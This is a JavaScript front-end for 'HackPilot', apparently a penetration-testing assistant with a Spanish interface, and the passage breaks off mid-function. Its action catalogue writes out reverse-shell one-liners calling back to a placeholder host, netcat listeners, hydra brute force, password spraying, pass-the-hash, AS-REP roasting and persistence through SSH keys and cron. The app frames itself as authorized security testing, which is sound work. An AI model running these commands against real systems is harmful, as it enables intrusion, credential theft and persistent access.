'use strict';
// ---- estado local de la UI ----
const UI = { cwd: '~', ports: [], findings: [], ip: null, name: null, running: false, liveSugg: [], vulns: [], sudoReady: false, pendingSudoCmd: null };
const svcName = {};
const hasBackend = () => !!(window.pywebview && window.pywebview.api);
const api = () => window.pywebview.api;
// almacenamiento seguro: usa localStorage si existe; si el motor lo deshabilita (WebKitGTK), usa memoria
const LS = (function(){
  try{ var s=window.localStorage; var k='__hp_t'; s.setItem(k,'1'); s.removeItem(k); return s; }
  catch(e){ var m={}; return {
    getItem:function(k){ return Object.prototype.hasOwnProperty.call(m,k)?m[k]:null; },
    setItem:function(k,v){ m[k]=String(v); },
    removeItem:function(k){ delete m[k]; }
  }; }
})();

const $ = s => document.querySelector(s);
const el = (h) => { const d = document.createElement('div'); d.innerHTML = h; return d.firstElementChild; };

// ---- terminal ----
const body = $('#termbody'), cmdIn = $('#cmd'), ps = $('#ps'), runEl = $('#running');
const esc = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
function termLine(cls, s){ const d=document.createElement('div'); d.className=cls; d.innerHTML=esc(s); body.appendChild(d); body.scrollTop=body.scrollHeight; }
function setRunning(v){ UI.running=v; runEl.classList.toggle('hide',!v); }

const history=[]; let hidx=0;
cmdIn.addEventListener('keydown', e=>{
  if(e.key==='Enter'){
    const v=cmdIn.value.trim(); if(!v) return;
    history.push(v); hidx=history.length;
    termLine('p', promptStr());
    termLine('cmd', '$ '+v);
    cmdIn.value='';
    runCmd(v);
  } else if(e.key==='ArrowUp'){ if(history.length){ hidx=Math.max(0,hidx-1); cmdIn.value=history[hidx]||''; e.preventDefault(); } }
  else if(e.key==='ArrowDown'){ if(history.length){ hidx=Math.min(history.length,hidx+1); cmdIn.value=history[hidx]||''; e.preventDefault(); } }
  else if(e.key==='c' && e.ctrlKey){ if(UI.running){ if(hasBackend()) api().cancel(); setRunning(false); termLine('m','^C'); } }
});
function promptStr(){ const base=UI.cwd.split('/').pop()||UI.cwd; return base+' ❯'; }

function launch(c){ history.push(c); hidx=history.length; termLine('p',promptStr()); termLine('cmd','$ '+c); runCmd(c); }
function requestSudo(cmd){
  const row=$('#sudo-row'), inp=$('#sudo-pw');
  UI.pendingSudoCmd=cmd||null;
  if(row){ row.classList.remove('hide'); }
  termLine('m','🔒 Este comando necesita sudo. Escribe tu contraseña arriba (recuadro naranja) y Enter; luego lo ejecuto.');
  if(inp) inp.focus();
}
function runCmd(v){
  if(hasBackend()){
    if(v.split(' ')[0]==='ia'){ api().ask_ai(v.slice(3)); return; }
    if(/(^|\s)sudo\s/.test(v) && !UI.sudoReady){ requestSudo(v); return; }
    setRunning(true); api().run_command(v); return;
  }
  // ---- fallback demo (sin backend, p. ej. en navegador) ----
  const k=v.split(' ')[0];
  if(k==='clear'){ body.innerHTML=''; return; }
  if(k==='nmap'){ termLine('out','Starting Nmap 7.95 ...'); termLine('out','22/tcp open ssh'); termLine('out','80/tcp open http'); hpOn('service',{port:'22',svc:'ssh'}); hpOn('service',{port:'80',svc:'http'}); termLine('m','— demo (sin backend) —'); return; }
  termLine('m', k+': demo de interfaz (ejecuta de verdad al abrir con python3 app.py)');
}

// ---- puente backend → UI ----
window.hpOn = function(event, p){
  if(event==='line'){ termLine(p.t==='cmd'?'cmd':(p.t==='err'?'err':'out'), p.t==='cmd'?('$ '+p.s):p.s); if(p.t!=='cmd') reactToLine(p.s); }
  else if(event==='done'){ setRunning(false); if(p.code===0) termLine('ok','✓ completado correctamente (exit 0)'); else termLine('err','✗ terminó con error (exit '+p.code+') — revisa la salida de arriba'); updateStatus(); }
  else if(event==='cwd'){ UI.cwd=p; ps.textContent=promptStr(); }
  else if(event==='clear'){ body.innerHTML=''; }
  else if(event==='service'){ addService(p.port,p.svc); }
  else if(event==='finding'){ const d=(p.svc||'')+(p.cve?(' '+p.cve):'')+(p.cvss?(' · CVSS '+p.cvss):''); addFinding(p.sev,p.where,d); }
  else if(event==='toast'){ termLine('m','• '+p); }
  else if(event==='intel'){ UI.intel=p; setRunning(false); termLine('m','• análisis listo — abre «Análisis inteligente»'); goSection('analisis'); renderNextStep(); saveSession(); }
  else if(event==='vulns'){ UI.vulns=p||[]; termLine('m','• vulnerabilidades priorizadas — abre «Vulnerabilidades»'); goSection('vulns'); saveSession(); }
  else if(event==='record'){ $('#rec-ind').classList.toggle('hide',!p.on); if(p.on&&p.path) termLine('m','● grabando en '+p.path); else if(!p.on) termLine('m','● grabación detenida'); }
  else if(event==='sysinfo'){ if(p.cpu!=null)$('#m-cpu').textContent=p.cpu+'%'; if(p.ram!=null)$('#m-ram').textContent=p.ram+'%'; }
};

// ---- servicios + fases ----
const SVCCOL={web:'var(--cyan)',ssh:'var(--amber)',smb:'var(--pink)',other:'var(--purple)'};
function svcCat(port){ const w=['80','443','8080','8000','8443','8888','8081','3000']; if(w.includes(port))return'web'; if(port==='22')return'ssh'; if(['139','445'].includes(port))return'smb'; return'other'; }
function addService(port,svc){
  if(UI.ports.includes(port))return; UI.ports.push(port); UI.ports.sort((a,b)=>a-b); svcName[port]=svc;
  const box=$('#svc'); if(box.querySelector('.muted'))box.innerHTML='';
  box.appendChild(el(`<div class="svc"><span class="dot" style="background:${SVCCOL[svcCat(port)]}"></span><span style="flex:1"><b>${port}</b>/tcp ${esc(svc)}</span></div>`));
  $('#s-ports').textContent=UI.ports.length; $('#s-ports2').textContent=UI.ports.length+' abiertos';
  refreshPhases(); refreshProgress(); saveSession();
}
function addFinding(sev,where,desc){
  UI.findings.push({sev,where,desc});
  const box=$('#findings'); if(box.querySelector('.muted'))box.innerHTML='';
  const cls=sev==='CRIT'?'crit':sev==='ALTO'?'alto':'medio';
  box.appendChild(el(`<div class="find"><span class="sev ${cls}">${sev}</span><span>${esc(where)} ${esc(desc)}</span></div>`));
  $('#s-find').textContent=UI.findings.length; refreshPhases(); refreshProgress(); saveSession();
}
function phaseState(){ if(!UI.ip||!UI.ports.length)return'recon'; if(!UI.findings.length)return'enum'; return'exp'; }
function refreshPhases(){
  const order=['recon','enum','exp','post','rep'], cur=phaseState(), ci=order.indexOf(cur);
  order.forEach((ph,i)=>{ const s=document.querySelector(`.step[data-ph="${ph}"]`); if(!s)return;
    s.classList.remove('done','cur','pend'); s.classList.add(i<ci?'done':i===ci?'cur':'pend');
    const ic=s.querySelector('.chk i'); ic.className='ti '+(i<ci?'ti-circle-check':i===ci?'ti-circle-dot':'ti-circle'); });
  renderNextStep();
}
function goTerm(){ if(cmdIn) cmdIn.focus(); }
function renderNextStep(){
  const nx=$('#nextstep'); if(!nx) return;
  if(!UI.ip){ nx.innerHTML='Fija el objetivo (IP) arriba y pulsa <b>FIJAR</b>.'; return; }
  let items=[];
  if(!UI.ports.length){
    items.push(['Correr Nmap completo','nmap -sS -p- -T4 --min-rate 2000 -oA nmap/allports {IP}']);
    items.push(['O análisis automático','__analyze__']);
  } else {
    const seen=new Set();
    detectedKinds().forEach(k=>(SVC_SUGG[k]||[]).forEach(a=>{ if(seen.has(a[1])||items.length>=5)return; seen.add(a[1]); items.push(a); }));
    if(!items.length) items.push(['Enumerar servicios','nmap -sVC -oA nmap/serv {IP}']);
  }
  nx.innerHTML='';
  const row=document.createElement('div'); row.className='act-row';
  items.forEach(a=>{ const b=mkBtn(a[0],'var(--green)','#1c5a3e'); b.onclick=()=>{ runAction(a[1]); goTerm(); }; row.appendChild(b); });
  nx.appendChild(row);
  if(UI.liveSugg && UI.liveSugg.length){
    nx.appendChild(el('<div class="sugg-h" style="margin-top:12px"><i class="ti ti-bulb" style="color:var(--amber)"></i> Según la respuesta de la máquina</div>'));
    UI.liveSugg.slice().reverse().forEach(([tip,acts])=>{
      const t=el('<div class="muted" style="font-size:11px;margin:4px 0 2px"></div>'); t.textContent='• '+tip; nx.appendChild(t);
      nx.appendChild(actRow(acts,{color:'var(--amber)',border:'#5e3f12',focusTerm:true}));
    });
  }
  if(UI.intel && UI.intel.next && UI.intel.next.length){
    const t=el('<div style="margin-top:8px;font-size:11px" class="muted"></div>');
    t.innerHTML=UI.intel.next.map(n=>'→ '+esc(n)).join('<br>');
    nx.appendChild(t);
  }
}
function refreshProgress(){
  const order=['recon','enum','exp','post','rep'], cur=phaseState(), ci=order.indexOf(cur);
  const pct=Math.round(100*(ci+ (cur==='exp'&&UI.findings.length?1:0.5))/5);
  const p=Math.min(100,pct); $('#s-pct').textContent=p+'%'; $('#s-ring').style.setProperty('--pct',p+'%');
}

// ---- fijar objetivo ----
$('#btn-fijar').onclick=()=>{
  const name=$('#in-name').value.trim(), ip=$('#in-ip').value.trim(), dom=$('#in-dom').value.trim();
  UI.ip=ip||null; UI.name=name||null;
  SEEN_REACT.clear(); UI.liveSugg=[];
  $('#s-ip').textContent=(ip||'—')+(dom?(' · '+dom):''); $('#s-name').textContent=name||'—';
  $('#st-ip').textContent=ip||'sin objetivo';
  if(hasBackend()) api().set_target(name,ip,dom).then(st=>{ if(st&&st.cwd){UI.cwd=st.cwd;ps.textContent=promptStr();} loadNotes(); });
  else { UI.cwd= name? ('~/hackpilot/'+name): '~'; ps.textContent=promptStr(); }
  refreshPhases(); refreshProgress(); saveSession(); updateStatus();
};

// ---- acciones rápidas ----
document.querySelectorAll('.qtool').forEach(q=>q.onclick=()=>{
  let c=q.dataset.cmd.replace(/\{IP\}/g, UI.ip||'<IP>');
  if(c.includes('<IP>')){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  launch(c);
});

// ---- navegación ----
const VIEWS={
  proyectos:['ti-folders','Proyectos / Sesiones','Gestiona varios objetivos/campañas sin mezclar información.'],
  scanner:['ti-radar','Scanner inteligente','Descubrimiento de puertos y servicios con Nmap en segundo plano.'],
  analisis:['ti-brain','Análisis inteligente','HackPilot corre el recon e identifica por ti: puertos, versiones, exploits, shares, mounts y el siguiente paso.'],
  osint:['ti-world-search','OSINT','Subdominios, correos, metadatos y huella pública del objetivo.'],
  mapa:['ti-affiliate','Cartografía de red','Mapa de activos, IPs, puertos y relaciones.'],
  servicios:['ti-server-2','Servicios y versiones','Detalle por puerto: servicio, versión, banner y CVEs.'],
  vulns:['ti-bug','Vulnerabilidades','Análisis y validación priorizada por CVSS.'],
  exploit:['ti-crosshair','Explotación','Explotación controlada dentro del alcance autorizado.'],
  shells:['ti-terminal','Shells / Sesiones','Sesiones activas (reverse shells, Sliver, Meterpreter).'],
  privesc:['ti-arrow-big-up-lines','Escalada de privilegios','SUID, sudo, kernel, servicios mal configurados.'],
  lateral:['ti-arrows-shuffle','Movimiento lateral','Pivoting entre hosts e identidades.'],
  persist:['ti-anchor','Persistencia simulada','Mecanismos de persistencia para la simulación.'],
  informes:['ti-file-text','Informes','Informe técnico y ejecutivo con hallazgos y evidencias.'],
  evidencias:['ti-folder','Gestión de evidencias','Repositorio central con hash de integridad.'],
  tools:['ti-tools','Herramientas','Lanzadores e integraciones (Nmap, Burp, Metasploit, Sliver…).'],
  ref:['ti-book','Referencia','Base de conocimiento, cheatsheets y TTPs.'],
  doctor:['ti-stethoscope','Doctor','Estado de dependencias e instalación de faltantes.'],
};
const vDash=document.querySelector('[data-view="dashboard"]'), vGen=document.querySelector('[data-view="generic"]');
document.querySelectorAll('#nav a').forEach(a=>a.onclick=()=>{
  document.querySelectorAll('#nav a').forEach(x=>x.classList.remove('active')); a.classList.add('active');
  const v=a.dataset.v;
  if(v==='dashboard'){ vDash.classList.remove('hide'); vGen.classList.add('hide'); return; }
  vDash.classList.add('hide'); vGen.classList.remove('hide');
  const d=VIEWS[v]||['ti-home',a.textContent.trim(),''];
  $('#gv-ico').className='ti '+d[0]; $('#gv-title').textContent=d[1];
  if(v==='vulns'){ renderVulns(); }
  else if(v==='evidencias'){ renderEvidence(); }
  else if(v==='servicios'){ renderServices(); }
  else if(v==='analisis'){ renderIntel(); }
  else if(v==='proyectos'){ renderSessions(); }
  else { $('#gv-desc').innerHTML=esc(d[2]); }
  if(v!=='analisis') renderActions(v);
});
function shareInfo(name){
  const n=String(name).toLowerCase().replace(/\$+$/,'');
  if(n==='anonymous'||n==='public'||n==='guest') return ['Acceso anónimo (entras SIN usuario ni clave). Suele ser el más jugoso: logs, backups o archivos con credenciales. Conéctate y descarga todo.','jugoso'];
  if(n==='ipc') return ['Canal de control (named pipes), NO de archivos. No busques documentos aquí; sirve para enumerar usuarios y políticas con enum4linux o rpcclient.','medio'];
  if(n==='print') return ['Drivers de impresora. Casi siempre denegado (como te salió ACCESS_DENIED) y rara vez útil.','bajo'];
  if(n==='c'||n==='admin') return ['Compartición administrativa del sistema (todo el disco). Solo accesible con credenciales de administrador.','bajo'];
  if(n==='netlogon'||n==='sysvol') return ['Share de dominio (Active Directory). Puede tener scripts o GPO con credenciales en texto; muy interesante en entornos Windows.','jugoso'];
  return ['Share personalizado (lo creó el admin). Conéctate y revísalo: puede tener documentos, config o credenciales.','medio'];
}
function ssQuery(label){
  // deja solo producto + versión para searchsploit (quita 21/ftp, tcp, nombres de protocolo…)
  return String(label||'')
    .replace(/\b\d+\/\w+\b/g,'')
    .replace(/\b(tcp|udp|ftp|ssh|http|https|smb|netbios-ssn|microsoft-ds|rpcbind|nfs|mysql|mssql|ldap|rdp|winrm|redis|telnet|smtp|pop3|imap)\b/gi,'')
    .replace(/[()]/g,' ').replace(/\s+/g,' ').trim();
}
function renderIntel(){
  const box=$('#gv-desc'); const p=UI.intel;
  if(!p){ box.innerHTML='<span class="muted">Aún no hay análisis. Fija el objetivo y pulsa <b style="color:var(--green)">⚡ Analizar</b> (arriba). HackPilot corre el recon y te identifica puertos, versiones, exploits, shares, mounts y <b>cómo atacarlos</b>.</span>'; return; }
  box.innerHTML='';
  const sect=(t)=>{ const d=el('<div class="panel" style="margin-bottom:10px"></div>'); d.appendChild(el('<h3>'+t+'</h3>')); return d; };
  // servicios
  const s1=sect('<i class="ti ti-server-2"></i> Servicios y versiones · '+p.ports.length+' puertos');
  if(p.services.length){ s1.insertAdjacentHTML('beforeend','<table style="width:100%;font-size:12px;border-collapse:collapse"><tr style="color:var(--muted);text-align:left"><th style="padding:4px">Puerto</th><th>Servicio</th><th>Versión</th></tr>'+p.services.map(s=>`<tr style="border-top:1px solid #15202f"><td style="padding:4px"><b>${esc(s.port)}</b>/tcp</td><td>${esc(s.name)}</td><td>${esc((s.product+' '+s.version).trim())||'—'}</td></tr>`).join('')+'</table>'); } else s1.insertAdjacentHTML('beforeend','<span class="muted">sin servicios</span>');
  box.appendChild(s1);
  // exploits (con botón buscar)
  const s2=sect('<i class="ti ti-bug" style="color:var(--amber)"></i> Exploits sugeridos (searchsploit)');
  if(p.exploits.length){ p.exploits.forEach(e=>{ const r=el('<div style="padding:6px 0;border-bottom:1px solid #15202f"></div>'); r.appendChild(el('<div><b style="color:var(--amber)">'+esc(e.service)+'</b> — '+e.count+' exploit(s)</div>')); if(e.top&&e.top.length) r.appendChild(el('<div class="muted" style="font-size:11px">'+e.top.map(esc).join('<br>')+'</div>')); const b=mkBtn('Buscar en searchsploit','var(--amber)','#5e3f12'); b.onclick=()=>{ runAction('searchsploit '+(ssQuery(e.service)||e.service)); goTerm(); }; const ln=el('<div class="act-line" style="margin-top:5px"></div>'); ln.appendChild(b); r.appendChild(ln); s2.appendChild(r); }); } else s2.insertAdjacentHTML('beforeend','<span class="muted">sin exploits conocidos para las versiones detectadas</span>');
  box.appendChild(s2);
  // shares SMB -> cómo atacarlos
  const s3=sect('<i class="ti ti-folder-share"></i> Shares SMB — cómo atacarlos');
  if(p.shares.length){ s3.insertAdjacentHTML('beforeend','<p class="why"><b>¿Por qué es aprovechable?</b> Un recurso compartido accesible sin credenciales (anonymous/guest) es una mala configuración: te deja <b>leer archivos internos</b> y buscar credenciales, claves SSH o backups; si además tiene <b>escritura</b>, puedes subir un payload. <b>Conectar</b> entra al share para navegarlo; <b>Ver permisos</b> (smbmap) te dice en cuáles tienes lectura/escritura — ahí está lo aprovechable.</p>'); p.shares.forEach(sh=>{ const name=(String(sh).match(/[\w$.\-]+/)||[sh])[0]; const info=shareInfo(name);
    const item=el('<div class="share-item"></div>');
    const r=el('<div class="intel-row"></div>'); r.appendChild(el('<code style="min-width:120px">'+esc(sh)+'</code><span class="badge-'+info[1]+'">'+(info[1]==='jugoso'?'prioritario':info[1]==='bajo'?'poco útil':'revisar')+'</span>'));
    const b1=mkBtn('Conectar','var(--green)','#1c5a3e'); b1.onclick=()=>{ runAction('smbclient //{IP}/'+name+' -N'); goTerm(); };
    const b2=mkBtn('Ver permisos','var(--cyan)','var(--line)'); b2.onclick=()=>{ runAction('smbmap -H {IP}'); goTerm(); };
    r.appendChild(b1); r.appendChild(b2); item.appendChild(r);
    item.appendChild(el('<div class="sharenote">'+esc(info[0])+'</div>'));
    s3.appendChild(item);
  }); } else s3.insertAdjacentHTML('beforeend','<span class="muted">—</span>');
  box.appendChild(s3);
  // mounts NFS -> cómo atacarlos
  const s4=sect('<i class="ti ti-database-share"></i> Mounts NFS — cómo atacarlos');
  if(p.mounts.length){ s4.insertAdjacentHTML('beforeend','<p class="why"><b>¿Por qué es aprovechable?</b> Un export NFS accesible deja <b>montar y leer (a veces escribir)</b> archivos del servidor sin autenticación: busca claves SSH privadas, backups o credenciales. Si está configurado con <b>no_root_squash</b>, escribes como root (p. ej. un binario SUID) y escalas. <b>Montar</b> accede a los archivos; <b>Ver exports</b> lista qué rutas comparte y con qué permisos.</p>'); p.mounts.forEach(m=>{ const path=(String(m).match(/\/[^\s*]+/)||['/'])[0]; const mp='/mnt/'+(path.split('/').filter(Boolean).pop()||'nfs');
    const item=el('<div class="share-item"></div>');
    const r=el('<div class="intel-row"></div>'); r.appendChild(el('<code style="min-width:120px">'+esc(m)+'</code>'));
    const b1=mkBtn('Montar','var(--green)','#1c5a3e'); b1.onclick=()=>{ runAction('sudo mkdir -p '+mp+' && sudo mount -t nfs {IP}:'+path+' '+mp+' && echo "[+] montado en '+mp+':" && ls -la '+mp); goTerm(); };
    const b2=mkBtn('Ver exports','var(--cyan)','var(--line)'); b2.onclick=()=>{ runAction('showmount -e {IP}'); goTerm(); };
    const b3=mkBtn('Ver montados','var(--cyan)','var(--line)'); b3.onclick=()=>{ runAction('findmnt -t nfs,nfs4 2>/dev/null || mount | grep -i nfs'); goTerm(); };
    const b4=mkBtn('Ver contenido','var(--cyan)','var(--line)'); b4.onclick=()=>{ runAction('ls -la '+mp); goTerm(); };
    r.appendChild(b1); r.appendChild(b2); r.appendChild(b3); r.appendChild(b4); item.appendChild(r);
    item.appendChild(el('<div class="sharenote">Montar deja el export en <code>'+esc(mp)+'</code> y lista su contenido. «Ver montados» muestra lo que ya tienes montado; «Ver contenido» vuelve a listar '+esc(mp)+'.</div>'));
    s4.appendChild(item);
  }); } else s4.insertAdjacentHTML('beforeend','<span class="muted">—</span>');
  box.appendChild(s4);
  // siguiente paso
  const s5=sect('<i class="ti ti-arrow-guide" style="color:var(--green)"></i> Siguiente paso — guiado');
  const seen=new Set(), acts=[];
  detectedKinds().forEach(k=>(SVC_SUGG[k]||[]).forEach(a=>{ if(seen.has(a[1]))return; seen.add(a[1]); acts.push(a); }));
  if(acts.length){ s5.insertAdjacentHTML('beforeend','<p class="sharenote" style="margin:0 0 6px">Pulsa para ejecutar el paso. En modo Aprendizaje cada botón explica qué hace.</p>'); s5.appendChild(actRow(acts,{color:'var(--green)',border:'#1c5a3e',focusTerm:true})); }
  if((p.next||[]).length){ s5.insertAdjacentHTML('beforeend','<div style="margin-top:8px">'+(p.next).map(n=>'<div class="muted" style="font-size:11px;padding:2px 0">→ '+esc(n)+'</div>').join('')+'</div>'); }
  if(!acts.length && !(p.next||[]).length) s5.insertAdjacentHTML('beforeend','<span class="muted">—</span>');
  box.appendChild(s5);
}
function renderDoctor(){
  const box=$('#gv-desc');
  box.insertAdjacentHTML('beforeend','<p class="muted" id="doc-msg">Comprobando herramientas…</p>');
  const paint=(tools)=>{
    const msg=$('#doc-msg'); if(msg) msg.remove();
    const wrap=document.createElement('div');
    const miss=tools.filter(t=>!t.ok);
    const grid=el('<div class="doc-grid"></div>');
    tools.forEach(t=>{ grid.appendChild(el('<div class="doc-item '+(t.ok?'ok':'no')+'"><i class="ti '+(t.ok?'ti-circle-check':'ti-circle-x')+'"></i> '+esc(t.name)+'</div>')); });
    wrap.appendChild(el('<div class="sugg-h"><i class="ti ti-stethoscope"></i> Estado de herramientas — '+(tools.length-miss.length)+'/'+tools.length+' instaladas</div>'));
    wrap.appendChild(grid);
    if(miss.length){
      wrap.appendChild(el('<div class="sugg-h" style="margin-top:14px;color:var(--red)">Faltan: '+miss.map(t=>esc(t.name)).join(', ')+'</div>'));
      const names=miss.map(t=>t.name);
      const apt=names.filter(n=>!['netexec','evil-winrm'].includes(n));
      const row=document.createElement('div'); row.className='act-row';
      if(apt.length){ const b=mkBtn('Instalar faltantes (apt)','var(--green)','#1c5a3e'); b.onclick=()=>{ runAction('sudo apt update && sudo apt install -y '+apt.join(' ')); goTerm(); }; row.appendChild(b); }
      if(names.includes('netexec')){ const b=mkBtn('Arreglar netexec','var(--amber)','#5e3f12'); b.onclick=()=>{ runAction('pipx install netexec || pip install --break-system-packages -U netexec'); goTerm(); }; row.appendChild(b); }
      if(names.includes('evil-winrm')){ const b=mkBtn('Instalar evil-winrm','var(--amber)','#5e3f12'); b.onclick=()=>{ runAction('sudo apt install -y evil-winrm || gem install evil-winrm'); goTerm(); }; row.appendChild(b); }
      wrap.appendChild(row);
      wrap.appendChild(el('<p class="muted" style="margin-top:8px;font-size:11px">Instalar pide sudo: usa el botón 🔓 sudo de la terminal para desbloquearlo.</p>'));
    } else { wrap.appendChild(el('<p class="muted" style="margin-top:10px">Todo listo. No falta nada. 🎉</p>')); }
    box.appendChild(wrap);
  };
  if(hasBackend() && api().check_tools){ api().check_tools().then(paint); }
  else { // fallback: nombres típicos marcados como desconocidos
    paint(['nmap','gobuster','ffuf','feroxbuster','nikto','whatweb','hydra','enum4linux-ng','smbclient','smbmap','searchsploit','netexec','evil-winrm','kerbrute','showmount'].map(n=>({name:n,ok:false})));
  }
}
const anBtn=document.getElementById('btn-analyze');
if(anBtn) anBtn.onclick=()=>{
  if(!UI.ip){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  termLine('m','• analizando… (nmap + searchsploit + SMB/NFS), puede tardar un poco');
  setRunning(true);
  if(hasBackend()) api().analyze(); else { termLine('m','(demo) análisis solo con backend'); setRunning(false); }
};

// ---- catálogo base por sección (siempre disponible) ----
const ACTIONS={
  scanner:[
    ['Ping (¿vivo?)','ping -c1 -W2 {IP}'],
    ['Nmap · todos los puertos TCP','nmap -sS -p- -T4 --min-rate 2000 -oA nmap/allports {IP}'],
    ['Nmap · versiones + scripts','nmap -sVC -oA nmap/serv {IP}'],
    ['Nmap · UDP top 100','sudo nmap -sU --top-ports 100 --open -oN nmap/udp.nmap {IP}'],
    ['Nmap · scripts vuln','nmap -sV --script vuln -oA nmap/vuln {IP}'],
    ['Análisis automático (identifica por ti)','__analyze__'],
  ],
  osint:[
    ['whois','whois {IP}'],
    ['Subdominios (subfinder)','subfinder -d {DOM}'],
    ['DNS (dig ANY)','dig any {DOM} @{IP}'],
    ['Transferencia de zona (AXFR)','dig axfr {DOM} @{IP}'],
  ],
  mapa:[
    ['Descubrir hosts (ping sweep)','nmap -sn {IP}/24 -oN nmap/hosts.nmap'],
    ['Traceroute','traceroute {IP}'],
  ],
  servicios:[
    ['Nmap versiones + scripts','nmap -sVC -oA nmap/serv {IP}'],
    ['Banners (whatweb)','whatweb http://{IP}'],
    ['Re-analizar todo','__analyze__'],
  ],
  vulns:[
    ['Nmap vuln scan (CVE/CVSS)','nmap -sV --script vuln -oA nmap/vuln {IP}'],
    ['Searchsploit (desde serv.nmap)','searchsploit --nmap nmap/serv.nmap'],
  ],
  exploit:[
    ['Buscar exploits del escaneo','searchsploit --nmap nmap/serv.nmap'],
    ['Copiar un exploit por ID','searchsploit -m <id>'],
    ['Metasploit','msfconsole -q'],
    ['SQLMap (web)','sqlmap -u "http://{IP}/?id=1" --batch'],
    ['Hydra · SSH','hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{IP}'],
    ['Hydra · login web','hydra -L users.txt -P rockyou.txt {IP} http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"'],
  ],
  shells:[
    ['Listener (nc)','nc -lvnp 4444'],
    ['Listener (rlwrap+nc)','rlwrap nc -lvnp 4444'],
    ['Servir archivos','python3 -m http.server 8000'],
    ['Estabilizar TTY','python3 -c "import pty;pty.spawn(\'/bin/bash\')"'],
    ['Reverse shell bash','bash -i >& /dev/tcp/{LHOST}/4444 0>&1'],
    ['Reverse shell python','python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("{LHOST}",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")\''],
  ],
  privesc:[
    ['sudo -l','sudo -l'],
    ['id / grupos','id'],
    ['Buscar SUID','find / -perm -4000 -type f 2>/dev/null || true'],
    ['Capabilities','getcap -r / 2>/dev/null'],
    ['Cron del sistema','cat /etc/crontab; ls -la /etc/cron.*'],
    ['¿/etc/passwd escribible?','ls -l /etc/passwd'],
    ['Kernel / SO','uname -a; cat /etc/os-release'],
    ['Descargar linpeas','wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -O loot/linpeas.sh && chmod +x loot/linpeas.sh'],
    ['Correr linpeas','loot/linpeas.sh | tee loot/linpeas.txt'],
  ],
  lateral:[
    ['netexec smb (spray)','netexec smb {IP} -u users.txt -p pass.txt'],
    ['psexec (impacket)','impacket-psexec DOM/USER@{IP}'],
    ['wmiexec (impacket)','impacket-wmiexec DOM/USER@{IP}'],
    ['Pass-the-hash (evil-winrm)','evil-winrm -i {IP} -u Administrator -H <hash>'],
    ['BloodHound (recolección)','bloodhound-python -d {DOM} -u USER -p PASS -ns {IP} -c all'],
  ],
  persist:[
    ['Añadir clave SSH','mkdir -p ~/.ssh && echo "<tu_pubkey>" >> ~/.ssh/authorized_keys'],
    ['Cron de persistencia','(crontab -l 2>/dev/null; echo "* * * * * <cmd>") | crontab -'],
  ],
  tools:[
    ['Nmap','nmap -sCV {IP}'],['Gobuster','gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt -t 40'],
    ['Nikto','nikto -h http://{IP}'],['enum4linux-ng','enum4linux-ng -A {IP}'],
    ['smbclient','smbclient -L //{IP}/ -N'],['smbmap','smbmap -H {IP}'],
    ['ffuf','ffuf -u http://{IP}/FUZZ -w /usr/share/wordlists/dirb/common.txt'],['feroxbuster','feroxbuster -u http://{IP}'],
    ['showmount (NFS)','showmount -e {IP}'],['evil-winrm','evil-winrm -i {IP} -u USER -p PASS'],
  ],
  doctor:[
    ['Ver herramientas instaladas','for t in nmap gobuster ffuf feroxbuster nikto whatweb hydra enum4linux-ng smbclient smbmap searchsploit netexec impacket-psexec evil-winrm kerbrute showmount; do command -v $t >/dev/null && echo "[ok] $t" || echo "[falta] $t"; done'],
    ['Instalar faltantes (apt)','sudo apt update && sudo apt install -y nmap gobuster ffuf feroxbuster nikto whatweb hydra smbclient smbmap exploitdb nfs-common'],
    ['impacket + evil-winrm','sudo apt install -y python3-impacket evil-winrm'],
    ['Arreglar netexec','pipx install netexec || pip install --break-system-packages -U netexec'],
  ],
};

// ---- motor de sugerencias según lo detectado (puertos/servicios) ----
const SVC_SUGG={
  ftp:  [['FTP anónimo','ftp {IP}'],['Exploits del servicio FTP','searchsploit <producto_ftp>']],
  ssh:  [['Fuerza bruta SSH','hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{IP}']],
  http: [['Directorios (gobuster)','gobuster dir -u http://{IP} -w /usr/share/wordlists/dirb/common.txt -t 40'],['Nikto','nikto -h http://{IP}'],['whatweb','whatweb http://{IP}'],['Exploits web (searchsploit)','searchsploit <cms/versión>']],
  smb:  [['enum4linux-ng','enum4linux-ng -A {IP}'],['Listar shares','smbclient -L //{IP}/ -N'],['smbmap','smbmap -H {IP}'],['netexec smb','netexec smb {IP} -u "" -p ""']],
  nfs:  [['Ver exports NFS','showmount -e {IP}'],['Montar export','sudo mkdir -p /mnt/nfs && sudo mount -t nfs {IP}:/ruta /mnt/nfs']],
  rpc:  [['Ver exports NFS','showmount -e {IP}']],
  ldap: [['ldapsearch (base)','ldapsearch -x -H ldap://{IP} -s base namingcontexts']],
  kerb: [['Enum usuarios (kerbrute)','kerbrute userenum -d {DOM} --dc {IP} users.txt'],['AS-REP roast (GetNPUsers)','impacket-GetNPUsers {DOM}/ -no-pass -usersfile users.txt -dc-ip {IP} -request -format hashcat']],
  mysql:[['Cliente MySQL','mysql -h {IP} -u root -p'],['Exploits MySQL','searchsploit mysql']],
  mssql:[['mssqlclient','impacket-mssqlclient DOM/USER@{IP} -windows-auth']],
  rdp:  [['Conectar RDP','xfreerdp /u:USER /p:PASS /v:{IP} /cert:ignore']],
  winrm:[['Evil-WinRM','evil-winrm -i {IP} -u USER -p PASS']],
  redis:[['Conectar Redis','redis-cli -h {IP}']],
};
function portKind(port,name){
  name=(name||'').toLowerCase(); port=String(port);
  if(['80','443','8080','8000','8443','8888','8081','3000'].includes(port)||name.includes('http')) return 'http';
  if(port==='21'||name.includes('ftp')) return 'ftp';
  if(port==='22'||name.includes('ssh')) return 'ssh';
  if(['139','445'].includes(port)||name.includes('smb')||name.includes('microsoft-ds')||name.includes('netbios')) return 'smb';
  if(port==='2049'||name.includes('nfs')) return 'nfs';
  if(port==='111'||name.includes('rpcbind')) return 'rpc';
  if(['389','636','3268'].includes(port)||name.includes('ldap')) return 'ldap';
  if(port==='88'||name.includes('kerber')) return 'kerb';
